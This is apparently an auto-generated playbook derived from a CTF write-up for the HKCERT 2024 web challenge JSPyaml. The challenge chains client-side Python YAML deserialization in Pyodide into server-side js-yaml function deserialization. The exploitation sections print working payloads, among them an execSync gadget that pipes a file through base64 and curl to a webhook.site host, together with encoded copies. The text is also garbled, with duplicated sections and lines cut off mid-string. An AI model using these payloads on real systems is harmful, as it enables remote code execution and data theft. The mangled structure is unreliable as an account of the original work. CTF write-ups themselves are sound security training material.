# JSPyaml

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9BCC9915847EC54A`
> Repository: siunam321/CTF-Writeups
> Original path: HKCERT-CTF-2024/Web/JSPyaml/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/JSPyaml/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** HKCERT CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 18 solves / 400 points Author: @Ozetta Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Solved by: @siunam 18 solves / 400 points Author: @Ozetta Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for JSPyaml and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

curl, python, strings, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can submit a YAML data. Let's try it! Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in JavaScript with framework "Express.js" 2. This challenge has a "bot" that can visit any URL that we provided, which indicates that this challenge involves with client-side vulnerabilities. Let's dive into

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:01:52(HKT)]
└> file jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip
jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:01:54(HKT)]
└> unzip jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip
Archive:  jspyaml_3c3a6ee9d56cc287a5852cc8873b594b.zip
   creating: web/
  inflating: web/proof.sh
  inflating: web/package.json
  inflating: web/Dockerfile
  inflating: web/server.js
  inflating: web/bot.js
  inflating: docker-compose.yml
```

**Expected:** [...]
COPY proof.sh /proof.sh
...
const express = require('express');
[...]
const cookieParser = require('cookie-parser');
[...]
const {URLSearchParams} = require('url');
const ip = require('ip');
[...]
const app = express();
app.use(cookieParser());
app.use(express.urlencoded({extended:false}));
[...]
app.post('/debug', (req, res) => {
    if(ip.isLoopback(req.ip) && req.cookies.debug === 'on'){
        const yaml = require('js-yaml');
        let schema = yaml.DEFAULT_SCHEMA.extend(require('js-yaml-js-types').all);
        try{
            let input = req.body.yaml;
            console.log(`Input: ${input}`);
            let output = yaml.load(input, {schema});
            console.log(`Output: ${output}`);
            res.json(output);
        }catch(e){
            res.status(400).send('Error');
        }
    }else{
        res.status(401).send('Unauthorized');
    }
});
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:43:49(HKT)]
└> cd web 
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml/web)-[2024.11.17|17:43:53(HKT)]
└> npm install    
[...]
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml/web)-[2024.11.17|17:44:12(HKT)]
└> node server.js
Serv

### enumeration: Enumeration (command 2)

Index page: In here, we can submit a YAML data. Let's try it! Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in JavaScript with framework "Express.js" 2. This challenge has a "bot" that can visit any URL that we provided, which indicates that this challenge involves with client-side vulnerabilities. Let's dive into

```bash
#!/bin/sh
echo <REDACTED_FLAG>
```

**Expected:** [...]
COPY proof.sh /proof.sh
...
const express = require('express');
[...]
const cookieParser = require('cookie-parser');
[...]
const {URLSearchParams} = require('url');
const ip = require('ip');
[...]
const app = express();
app.use(cookieParser());
app.use(express.urlencoded({extended:false}));
[...]
app.post('/debug', (req, res) => {
    if(ip.isLoopback(req.ip) && req.cookies.debug === 'on'){
        const yaml = require('js-yaml');
        let schema = yaml.DEFAULT_SCHEMA.extend(require('js-yaml-js-types').all);
        try{
            let input = req.body.yaml;
            console.log(`Input: ${input}`);
            let output = yaml.load(input, {schema});
            console.log(`Output: ${output}`);
            res.json(output);
        }catch(e){
            res.status(400).send('Error');
        }
    }else{
        res.status(401).send('Unauthorized');
    }
});
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:43:49(HKT)]
└> cd web 
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml/web)-[2024.11.17|17:43:53(HKT)]
└> npm install    
[...]
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml/web)-[2024.11.17|17:44:12(HKT)]
└> node server.js
Serv

### enumeration: Enumeration (command 3)

Index page: In here, we can submit a YAML data. Let's try it! Hmm... There's not much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in JavaScript with framework "Express.js" 2. This challenge has a "bot" that can visit any URL that we provided, which indicates that this challenge involves with client-side vulnerabilities. Let's dive into

```javascript
const yaml = require('js-yaml');
const unsafe = require('js-yaml-js-types').all;

const schema = yaml.DEFAULT_SCHEMA.extend(unsafe);

const src = `
- !!js/regexp /pattern/gim
- !!js/undefined ''
- !!js/function 'function () { return true }'
`

yaml.load(src, { schema });
```

**Expected:** [...]
COPY proof.sh /proof.sh
...
const express = require('express');
[...]
const cookieParser = require('cookie-parser');
[...]
const {URLSearchParams} = require('url');
const ip = require('ip');
[...]
const app = express();
app.use(cookieParser());
app.use(express.urlencoded({extended:false}));
[...]
app.post('/debug', (req, res) => {
    if(ip.isLoopback(req.ip) && req.cookies.debug === 'on'){
        const yaml = require('js-yaml');
        let schema = yaml.DEFAULT_SCHEMA.extend(require('js-yaml-js-types').all);
        try{
            let input = req.body.yaml;
            console.log(`Input: ${input}`);
            let output = yaml.load(input, {schema});
            console.log(`Output: ${output}`);
            res.json(output);
        }catch(e){
            res.status(400).send('Error');
        }
    }else{
        res.status(401).send('Unauthorized');
    }
});
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|17:43:49(HKT)]
└> cd web 
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml/web)-[2024.11.17|17:43:53(HKT)]
└> npm install    
[...]
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml/web)-[2024.11.17|17:44:12(HKT)]
└> node server.js
Serv

### exploitation: Exploitation

Armed with above information, the exploitation steps are: 1. Prepare our client-side YAML deserialization payload, which sets the bot's cookie and send a POST request to the debug route 2. Send URL http://localhost:3000/# to the bot 3. The bot visits our URL, executes our client-side YAML deserialization payload 4. The bot sends our server-side YAML deserialization payload to the debug route 5. The server-side payload exfiltrate the flag via OOB (Out-of-Band) data exfiltration. (Because we can't

```javascript
app.post('/report', async (req, res) => {
    const url = req.body.url;
    browse(url);
});
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|20:12:44(HKT)]
└> docker compose up                                                    
[...]
[+] Running 2/2
 ✔ Network jspyaml_default      Created                                                                0.1s 
 ✔ Container jspyaml-jspyaml-1  Created                                                                0.0s 
Attaching to jspyaml-1
jspyaml-1  | Server is running at http://localhost:3000
...
InRvU3RyaW5nIjogITx0YWc6eWFtbC5vcmcsMjAwMjpqcy9mdW5jdGlvbj4gImZ1bmN0aW9uICgpe2NvbnNvbGUubG9nKHByb2Nlc3MubWFpbk1vZHVsZS5yZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2NhdCAvcHJvb2Yuc2ggfCBiYXNlNjQgLXcwIHwgY3VybCAtZCBALSBodHRwczovL3dlYmhvb2suc2l0ZS8xZGVkNjAxZC1mM2YxLTQwZWItYTk5Yy1hYjk3NDYzNDY0MjUnKS50b1N0cmluZygpKX0i
...
%21%21python%2Fobject%2Fnew%3Atype%0A%20%20args%3A%20%5B%22z%22%2C%20%21%21python%2Ftuple%20%5B%5D%2C%20%7B%22extend%22%3A%20%21%21python%2Fname%3Aexec%20%7D%5D%0A%20%20listitems%3A%20%22%5Cx70%5Cx72%5Cx69%5Cx6e%5Cx74%5Cx28%5Cx5f%5Cx5f%5Cx69%5Cx6d%5Cx70%5Cx6f%5Cx72%5Cx74%5Cx5f%5Cx5f%5Cx28%5Cx27%5Cx70%5Cx79%5Cx6f%5Cx64%5Cx69%5Cx64%5Cx65%5Cx27%5Cx29%5Cx2e%5Cx63%5Cx6f%5Cx64%5Cx65%5Cx2e%5Cx72%5Cx75%5Cx6

### exploitation: Exploitation (command 2)

Armed with above information, the exploitation steps are: 1. Prepare our client-side YAML deserialization payload, which sets the bot's cookie and send a POST request to the debug route 2. Send URL http://localhost:3000/# to the bot 3. The bot visits our URL, executes our client-side YAML deserialization payload 4. The bot sends our server-side YAML deserialization payload to the debug route 5. The server-side payload exfiltrate the flag via OOB (Out-of-Band) data exfiltration. (Because we can't

Documented artifact:
"toString": ! "function (){console.log(process.mainModule.require('child_process').execSync('cat /proof.sh | base64 -w0 | curl -d @- https://webhook.site/1ded601d-f3f1-40eb-a99c-ab9746346425').toString())}"

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|20:12:44(HKT)]
└> docker compose up                                                    
[...]
[+] Running 2/2
 ✔ Network jspyaml_default      Created                                                                0.1s 
 ✔ Container jspyaml-jspyaml-1  Created                                                                0.0s 
Attaching to jspyaml-1
jspyaml-1  | Server is running at http://localhost:3000
...
InRvU3RyaW5nIjogITx0YWc6eWFtbC5vcmcsMjAwMjpqcy9mdW5jdGlvbj4gImZ1bmN0aW9uICgpe2NvbnNvbGUubG9nKHByb2Nlc3MubWFpbk1vZHVsZS5yZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2NhdCAvcHJvb2Yuc2ggfCBiYXNlNjQgLXcwIHwgY3VybCAtZCBALSBodHRwczovL3dlYmhvb2suc2l0ZS8xZGVkNjAxZC1mM2YxLTQwZWItYTk5Yy1hYjk3NDYzNDY0MjUnKS50b1N0cmluZygpKX0i
...
%21%21python%2Fobject%2Fnew%3Atype%0A%20%20args%3A%20%5B%22z%22%2C%20%21%21python%2Ftuple%20%5B%5D%2C%20%7B%22extend%22%3A%20%21%21python%2Fname%3Aexec%20%7D%5D%0A%20%20listitems%3A%20%22%5Cx70%5Cx72%5Cx69%5Cx6e%5Cx74%5Cx28%5Cx5f%5Cx5f%5Cx69%5Cx6d%5Cx70%5Cx6f%5Cx72%5Cx74%5Cx5f%5Cx5f%5Cx28%5Cx27%5Cx70%5Cx79%5Cx6f%5Cx64%5Cx69%5Cx64%5Cx65%5Cx27%5Cx29%5Cx2e%5Cx63%5Cx6f%5Cx64%5Cx65%5Cx2e%5Cx72%5Cx75%5Cx6

### exploitation: Exploitation (command 3)

Armed with above information, the exploitation steps are: 1. Prepare our client-side YAML deserialization payload, which sets the bot's cookie and send a POST request to the debug route 2. Send URL http://localhost:3000/# to the bot 3. The bot visits our URL, executes our client-side YAML deserialization payload 4. The bot sends our server-side YAML deserialization payload to the debug route 5. The server-side payload exfiltrate the flag via OOB (Out-of-Band) data exfiltration. (Because we can't

Documented artifact:
!!python/object/new:type
  args: ["z", !!python/tuple [], {"extend": !!python/name:exec }]
  listitems: "print(__import__('pyodide').code.run_js('document.cookie=`debug=on`;const data=new URLSearchParams();data.append(`yaml`, `\"toString\": ! \"function (){console.log(process.mainModule.require(\'child_process\').execSync(\'cat /proof.sh | base64 -w0 | curl -d @- https://webhook.site/1ded601d-f3f1-40eb-a99c-ab9746346425\').toString())}\"`);fetch(`//localhost:3000/debug`,{method:`POST`,body:data})'))"

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/JSPyaml)-[2024.11.17|20:12:44(HKT)]
└> docker compose up                                                    
[...]
[+] Running 2/2
 ✔ Network jspyaml_default      Created                                                                0.1s 
 ✔ Container jspyaml-jspyaml-1  Created                                                                0.0s 
Attaching to jspyaml-1
jspyaml-1  | Server is running at http://localhost:3000
...
InRvU3RyaW5nIjogITx0YWc6eWFtbC5vcmcsMjAwMjpqcy9mdW5jdGlvbj4gImZ1bmN0aW9uICgpe2NvbnNvbGUubG9nKHByb2Nlc3MubWFpbk1vZHVsZS5yZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2NhdCAvcHJvb2Yuc2ggfCBiYXNlNjQgLXcwIHwgY3VybCAtZCBALSBodHRwczovL3dlYmhvb2suc2l0ZS8xZGVkNjAxZC1mM2YxLTQwZWItYTk5Yy1hYjk3NDYzNDY0MjUnKS50b1N0cmluZygpKX0i
...
%21%21python%2Fobject%2Fnew%3Atype%0A%20%20args%3A%20%5B%22z%22%2C%20%21%21python%2Ftuple%20%5B%5D%2C%20%7B%22extend%22%3A%20%21%21python%2Fname%3Aexec%20%7D%5D%0A%20%20listitems%3A%20%22%5Cx70%5Cx72%5Cx69%5Cx6e%5Cx74%5Cx28%5Cx5f%5Cx5f%5Cx69%5Cx6d%5Cx70%5Cx6f%5Cx72%5Cx74%5Cx5f%5Cx5f%5Cx28%5Cx27%5Cx70%5Cx79%5Cx6f%5Cx64%5Cx69%5Cx64%5Cx65%5Cx27%5Cx29%5Cx2e%5Cx63%5Cx6f%5Cx64%5Cx65%5Cx2e%5Cx72%5Cx75%5Cx6

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKCERT-CTF-2024/Web/JSPyaml/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/JSPyaml/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
